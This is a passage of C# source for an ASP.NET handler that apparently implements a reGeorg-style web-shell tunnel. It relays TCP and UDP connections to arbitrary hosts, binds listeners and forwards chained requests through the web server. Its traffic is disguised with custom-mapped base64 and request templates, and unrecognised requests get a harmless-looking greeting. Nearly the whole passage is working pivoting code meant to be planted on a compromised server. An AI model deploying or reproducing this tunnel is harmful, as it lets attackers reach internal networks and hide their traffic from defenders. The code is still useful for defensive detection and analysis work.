                try { listener.Close(); } catch (Exception) {}
            }
        }, null);
    }

    public IAsyncResult BeginProcessRequest(HttpContext context, AsyncCallback callback, Object extraData) {
        RogerAsyncResult result = new RogerAsyncResult(callback, extraData);
        ThreadPool.QueueUserWorkItem(delegate(Object state) {
            Exception error = null;
            try {
                ProcessRequest(context);
            } catch (Exception ex) {
                error = ex;
            }
            result.Complete(error);
        });
        return result;
    }

    public void EndProcessRequest(IAsyncResult result) {
        RogerAsyncResult rogerResult = result as RogerAsyncResult;
        if (rogerResult == null) throw new ArgumentException("Invalid async result");
        rogerResult.AsyncWaitHandle.WaitOne();
        if (rogerResult.Error != null) throw rogerResult.Error;
    }

    public void ProcessRequest (HttpContext context) {

        int DATA          = 1;
        int CMD           = 2;
        int MARK          = 3;
        int STATUS        = 4;
        int ERROR         = 5;
        int IP            = 6;
        int PORT          = 7;
        int REDIRECTURL   = 8;
        int FORCEREDIRECT = 9;
        int UDPFRAG       = 10;
        int DATACOMP      = 11;
        int READBUFOPT    = 12;
        int MAXREADOPT    = 13;
        int UDPFRAGOPT    = 14;
        int HALFCLOSEOPT  = 15;
        int CLIENTCOMPOPT = 16;
        int SERVERCOMPOPT = 17;
        int CLIENTLIMITOPT = 18;
        int SERVERLIMITOPT = 19;
        int UDPTIMEOUTOPT = 20;
        int MODEOPT = 21;
        int MODES = 22;

        String rogerHello = "Roger says, 'All seems fine'";

        Object[] info  = new Object[40];
        Object[] rinfo = new Object[40];

        String en = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        String de = "BASE64 CHARSLIST";

        String requestDataHead = "";
        String requestDataTail = "";

        if (context.Request.ContentLength > 0) {
            byte[] buff = ReadRequestBody(context.Request.InputStream, context.Request.ContentLength);
            String inputData = Encoding.Default.GetString(buff);
            if (USE_REQUEST_TEMPLATE == 1 && inputData.Length > 0) {
                requestDataHead = inputData.Substring(0, START_INDEX);
                requestDataTail = inputData.Substring(inputData.Length - END_INDEX, END_INDEX);

                inputData = inputData.Substring(START_INDEX);
                inputData = inputData.Substring(0, inputData.Length - END_INDEX);
            }
            byte[] data = Base64DecodeMapped(inputData);
            info = blv_decode(data);
        }

        String rUrl = (String) info[REDIRECTURL];
        if (rUrl != null){
            String redirectMode = (String)info[MODEOPT];
            if (redirectMode != null && !redirectMode.Equals("classic", StringComparison.OrdinalIgnoreCase)) {
                rinfo[STATUS] = "FAIL";
                rinfo[ERROR] = "Redirection is supported in classic mode only";
                context.Response.StatusCode = HTTPCODE;
                context.Response.Write(Base64EncodeMapped(blv_encode(rinfo, "optimal", 1024)));
                return;
            }
            Uri u = new Uri(rUrl);
            WebRequest request = WebRequest.Create(u);
            request.Timeout = 30000;
            request.Method = context.Request.HttpMethod;
            foreach (string key in context.Request.Headers)
            {
                try{
                    request.Headers.Add(key, context.Request.Headers.Get(key));
                } catch (Exception e){}
            }

            try{
                Stream body = request.GetRequestStream();
                info[REDIRECTURL] = null;
                byte[] data = Encoding.Default.GetBytes(String.Concat(requestDataHead, Base64EncodeMapped(blv_encode(info)), requestDataTail));
                body.Write(data, 0, data.Length);
                body.Close();
            } catch (Exception e){}

            HttpWebResponse response = (HttpWebResponse)request.GetResponse();
            WebHeaderCollection webHeader = response.Headers;
            for (int i=0;i < webHeader.Count; i++)
            {
                string rkey = webHeader.GetKey(i);
                if (rkey != "Content-Length" && rkey != "Transfer-Encoding")
                    context.Response.AddHeader(rkey, webHeader[i]);
            }

            string rbody = ReadLimitedText(response.GetResponseStream(), MAX_REDIRECT_BODY_SIZE);
            context.Response.AddHeader("Content-Length", rbody.Length.ToString());
            context.Response.Write(rbody);
            return;
        }

        context.Response.StatusCode = HTTPCODE;
        CleanupExpiredStates(context.Application, TCP_IDLE_TIMEOUT);
        String cmd = (String) info[CMD];
        if (cmd != null) {
            String mark = (String) info[MARK];
            if (cmd == "CAPS") {
                rinfo[STATUS] = "OK";
                rinfo[MODES] = "classic,half";
            } else if (cmd == "PROBE") {
                rinfo[STATUS] = "OK";
            } else if (cmd == "UPDATE_SETTINGS") {
                TunnelState state = GetState(context.Application, mark);
                if (state != null) {
                    UpdateState(state, info, READBUFOPT, MAXREADOPT, UDPFRAGOPT, HALFCLOSEOPT, SERVERCOMPOPT, SERVERLIMITOPT, UDPTIMEOUTOPT);
                    rinfo[STATUS] = "OK";
                } else {
                    rinfo[STATUS] = "FAIL";
                    rinfo[ERROR] = "Session is closed";
                }
            } else if (cmd == "CONNECT") {
                TunnelState state = ReserveState(context.Application, mark, MAX_SERVER_SESSIONS);
                Socket sender = null;
                if (state == null) {
                    rinfo[STATUS] = "FAIL";
                    rinfo[ERROR] = "Session mark already in use or server session limit reached";
                } else try {
                    String target = (String) info[IP];
                    int port = int.Parse((String) info[PORT]);
                    IPAddress ip = ResolveAddress(target);
                    sender = new Socket(ip.AddressFamily, SocketType.Stream, ProtocolType.Tcp);
                    ConnectWait(sender, new IPEndPoint(ip, port), 2000);
                    sender.Blocking = false;
                    ConfigureState(state, info, READBUFOPT, MAXREADOPT, UDPFRAGOPT, HALFCLOSEOPT, SERVERCOMPOPT, SERVERLIMITOPT, UDPTIMEOUTOPT, READBUF, MAXREADSIZE, UDPFRAGSIZE, UDP_IDLE_TIMEOUT, HALF_CLOSE_MODE);
                    if (!CommitReservedState(context.Application, mark, state, sender, null)) throw new InvalidOperationException("Session setup cancelled");
                    sender = null;
                    rinfo[STATUS] = "OK";
                } catch (Exception ex) {
                    if (sender != null) sender.Close();
                    RemoveStateIfCurrent(context.Application, mark, state);
                    rinfo[STATUS] = "FAIL";
                    rinfo[ERROR] = ex.Message;
                }
            } else if (cmd == "BIND") {
                TunnelState state = ReserveState(context.Application, mark, MAX_SERVER_SESSIONS);
                if (state == null) {
                    rinfo[STATUS] = "FAIL";
                    rinfo[ERROR] = "Session mark already in use or server session limit reached";
                } else {
                    Socket pendingListener = null;
                    try {
                    String target = (String) info[IP];
                    int port = int.Parse((String) info[PORT]);
                    IPAddress ip = ResolveAddress(target);
                    pendingListener = new Socket(ip.AddressFamily, SocketType.Stream, ProtocolType.Tcp);
                    pendingListener.Bind(new IPEndPoint(ip, port));
                    pendingListener.Listen(1);
                    ConfigureState(state, info, READBUFOPT, MAXREADOPT, UDPFRAGOPT, HALFCLOSEOPT, SERVERCOMPOPT, SERVERLIMITOPT, UDPTIMEOUTOPT, READBUF, MAXREADSIZE, UDPFRAGSIZE, UDP_IDLE_TIMEOUT, HALF_CLOSE_MODE);
                    if (!CommitReservedState(context.Application, mark, state, null, pendingListener)) throw new InvalidOperationException("Session setup cancelled");
                    Socket listener = pendingListener;
                    pendingListener = null;
                    BeginAcceptPeer(state, listener);
                    rinfo[STATUS] = "OK";
                    rinfo[IP] = ((IPEndPoint)listener.LocalEndPoint).Address.ToString();
                    rinfo[PORT] = ((IPEndPoint)listener.LocalEndPoint).Port.ToString();
                    } catch (Exception ex) {
                        if (pendingListener != null) try { pendingListener.Close(); } catch (Exception) {}
                        RemoveStateIfCurrent(context.Application, mark, state);
                        rinfo[STATUS] = "FAIL";
                        rinfo[ERROR] = ex.Message;
                    }
                }
            } else if (cmd == "UDP") {
                TunnelState state = ReserveState(context.Application, mark, MAX_SERVER_SESSIONS);
                if (state == null) {
                    rinfo[STATUS] = "FAIL";
                    rinfo[ERROR] = "Session mark already in use or server session limit reached";
                } else {
                    Socket relay = null;
                    try {
                    String target = (String) info[IP];
                    int port = int.Parse((String) info[PORT]);
                    IPAddress ip = ResolveAddress(target);
                    relay = new Socket(ip.AddressFamily, SocketType.Dgram, ProtocolType.Udp);
                    relay.Bind(new IPEndPoint(ip, port));
                    // Give classic READ requests a short long-poll window so they do not
                    // repeatedly miss fast UDP replies and force a client-side backoff.
                    relay.Blocking = true;
                    relay.ReceiveTimeout = 250;
                    ConfigureState(state, info, READBUFOPT, MAXREADOPT, UDPFRAGOPT, HALFCLOSEOPT, SERVERCOMPOPT, SERVERLIMITOPT, UDPTIMEOUTOPT, READBUF, MAXREADSIZE, UDPFRAGSIZE, UDP_IDLE_TIMEOUT, HALF_CLOSE_MODE);
                    if (!CommitReservedState(context.Application, mark, state, relay, null)) throw new InvalidOperationException("Session setup cancelled");
                    rinfo[STATUS] = "OK";
                    rinfo[IP] = ((IPEndPoint)relay.LocalEndPoint).Address.ToString();
                    rinfo[PORT] = ((IPEndPoint)relay.LocalEndPoint).Port.ToString();
                    } catch (Exception ex) {
                        if (relay != null) try { relay.Close(); } catch (Exception) {}
                        RemoveStateIfCurrent(context.Application, mark, state);
                        rinfo[STATUS] = "FAIL";
                        rinfo[ERROR] = ex.Message;
                    }
                }
            } else if (cmd == "CHECK") {
                rinfo[STATUS] = "OK";
                TunnelState state = GetState(context.Application, mark);
                if (state != null) {
                    lock (state.Sync) {
                        if (state.Socket != null && state.Socket.Connected) {
                            IPEndPoint remote = state.Socket.RemoteEndPoint as IPEndPoint;
                            if (remote != null) {
                                rinfo[IP] = remote.Address.ToString();
                                rinfo[PORT] = remote.Port.ToString();
                            }
                        }
                    }
                }
            } else if (cmd == "DISCONNECT") {
                RemoveState(context.Application, mark);
                rinfo[STATUS] = "OK";
            } else {
                TunnelState state = GetState(context.Application, mark);
                if (state == null || state.Closed) {
                    rinfo[STATUS] = "FAIL";
                    rinfo[ERROR] = "Session is closed";
                } else if (cmd == "SHUT_WR") {
                    try {
                        lock (state.WriteSync) {
                            if (!state.LocalWriteClosed) {
                                state.Socket.Shutdown(SocketShutdown.Send);
                                state.LocalWriteClosed = true;
                            }
                        }
                        rinfo[STATUS] = "OK";
                    } catch (Exception ex) {
                        rinfo[STATUS] = "FAIL";
                        rinfo[ERROR] = ex.Message;
                    }
                } else if (cmd == "DOWNLINK") {
                    String streamCompression = state != null ? state.ServerCompression : CompressionSetting(info, SERVERCOMPOPT, "optimal");
                    int streamLimit = state != null ? state.ServerOptimalLimit : IntSetting(info, SERVERLIMITOPT, 1024);
                    context.Response.Clear();
                    context.Response.Buffer = false;
                    context.Response.BufferOutput = false;
                    context.Response.ContentType = "application/octet-stream";
                    context.Response.Cache.SetCacheability(HttpCacheability.NoCache);
                    context.Response.Cache.SetNoStore();
                    context.Response.AddHeader("X-Accel-Buffering", "no");
                    DateTime lastHeartbeat = DateTime.UtcNow;
                    TimeSpan heartbeatInterval = TimeSpan.FromSeconds(5);
                    while (true) {
                        Object[] frameInfo = new Object[40];
                        int action = FillDownlinkFrame(frameInfo, state, DATA, CMD, STATUS, ERROR, IP, PORT, UDPFRAG);
                        if (action == 2) break;
                        if (Convert.ToString(frameInfo[CMD]) == "HEARTBEAT" && DateTime.UtcNow - lastHeartbeat < heartbeatInterval) {
                            Thread.Sleep(50);
                            continue;
                        }
                        WriteStreamFrame(context.Response, frameInfo, streamCompression, streamLimit, en, de);
                        if (Convert.ToString(frameInfo[CMD]) == "HEARTBEAT") {
                            lastHeartbeat = DateTime.UtcNow;
                        }
                        if (action == 1) break;
                        Thread.Sleep(50);
                    }
                    return;
                } else if (cmd == "FORWARD") {
                    try {
                        Socket s = state.Socket;
                        if (s == null) throw new InvalidOperationException("BIND is waiting for a peer");
                        if (s.ProtocolType == ProtocolType.Tcp) {
                            lock (state.WriteSync) {
                                if (state.LocalWriteClosed) throw new InvalidOperationException("Write side is closed");
                                SendAll(s, (byte[])info[DATA]);
                            }
                        } else {
                            String target = (String)info[IP];
                            int port = int.Parse((String)info[PORT]);
                            IPAddress ip = ResolveAddress(target);
                            IPEndPoint remote = new IPEndPoint(ip, port);
                            lock (state.WriteSync) {
                                state.LastUdpActivity = DateTime.UtcNow;
                                byte[] packetData = UdpReassembleFragment(state.UdpIn, (byte[])info[DATA], (byte[])info[UDPFRAG]);
                                if (packetData != null) {
                                    s.SendTo(packetData, remote);
                                }
                            }
                        }
                        rinfo[STATUS] = "OK";
                    } catch (Exception ex) {
                        RemoveStateIfCurrent(context.Application, mark, state);
                        rinfo[STATUS] = "FAIL";
                        rinfo[ERROR] = ex.Message;
                    }
                } else if (cmd == "READ") {
                    try {
                        lock (state.ReadSync) {
                            Socket s = state.Socket;
                            if (s == null) throw new InvalidOperationException("BIND is waiting for a peer");
                            if (s.ProtocolType == ProtocolType.Tcp) {
                                byte[] readBuff = SessionBuffer(ref state.TcpReadBuffer, Math.Min(state.ReadBuf, state.MaxReadSize));
                                byte[] readData = SessionBuffer(ref state.TcpAccumBuffer, state.MaxReadSize);
                                int readLen = 0;
                                int c = -1;
                                try {
                                    while (readLen < state.MaxReadSize) {
                                        int remaining = state.MaxReadSize - readLen;
                                        c = BeginReceiveReady(s, readBuff, 0, Math.Min(readBuff.Length, remaining));
                                        if (c <= 0) break;
                                        System.Buffer.BlockCopy(readBuff, 0, readData, readLen, c);
                                        readLen += c;
                                        if (c < Math.Min(readBuff.Length, remaining)) break;
                                    }
                                } catch (SocketException ex) {
                                    if (!IsWouldBlock(ex)) throw;
                                }
                                if (readLen > 0) {
                                    byte[] newBuff = new byte[readLen];
                                    System.Buffer.BlockCopy(readData, 0, newBuff, 0, readLen);
                                    rinfo[DATA] = newBuff;
                                }
                                rinfo[STATUS] = "OK";
                                if (c == 0) {
                                    state.RemoteWriteClosed = true;
                                    if (state.HalfCloseMode) rinfo[CMD] = "SHUT_WR";
                                    else if (readLen == 0) {
                                        rinfo[STATUS] = "FAIL";
                                        rinfo[ERROR] = "Session is closed";
                                    }
                                }
                            } else {
                                if ((DateTime.UtcNow - state.LastUdpActivity).TotalSeconds > state.UdpIdleTimeout) {
                                    RemoveStateIfCurrent(context.Application, mark, state);
                                    rinfo[STATUS] = "FAIL";
                                    rinfo[ERROR] = "Session is closed";
                                } else {
                                byte[] readBuff = new byte[65497];
                                if (state.UdpOut.Count == 0) {
                                    try {
                                        EndPoint remote = AnyEndPoint(s);
                                        int count = s.ReceiveFrom(readBuff, ref remote);
                                        if (count > 0) {
                                            state.LastUdpActivity = DateTime.UtcNow;
                                            byte[] packet = new byte[count];
                                            System.Buffer.BlockCopy(readBuff, 0, packet, 0, count);
                                            foreach (Object[] fragment in UdpFragmentPayload(packet, state.UdpFragSize))
                                                state.UdpOut.Enqueue(new Object[]{fragment, remote});
                                        }
                                    } catch (SocketException ex) {
                                        if (!IsWouldBlock(ex)) throw;
                                    }
                                }
                                if (state.UdpOut.Count > 0) {
                                    Object[] packet = state.UdpOut.Dequeue();
                                    Object[] fragment = (Object[])packet[0];
                                    IPEndPoint remote = (IPEndPoint)packet[1];
                                    if (fragment[0] != null) rinfo[UDPFRAG] = (byte[])fragment[0];
                                    rinfo[IP] = remote.Address.ToString();
                                    rinfo[PORT] = remote.Port.ToString();
                                    rinfo[DATA] = (byte[])fragment[1];
                                }
                                rinfo[STATUS] = "OK";
                                }
                            }
                        }
                    } catch (Exception ex) {
                        rinfo[STATUS] = "FAIL";
                        rinfo[ERROR] = ex.Message;
                    }
                }
            }
            TunnelState responseState = GetState(context.Application, mark);
            String responseCompression = responseState != null ? responseState.ServerCompression : CompressionSetting(info, SERVERCOMPOPT, "optimal");
            int responseLimit = responseState != null ? responseState.ServerOptimalLimit : IntSetting(info, SERVERLIMITOPT, 1024);
            context.Response.Write(Base64EncodeMapped(blv_encode(rinfo, responseCompression, responseLimit)));
        } else {
            context.Response.Write(Encoding.Default.GetString(Base64DecodeMapped(rogerHello)));
        }
    }

    public bool IsReusable {
        get {
            return false;
        }
    }
}
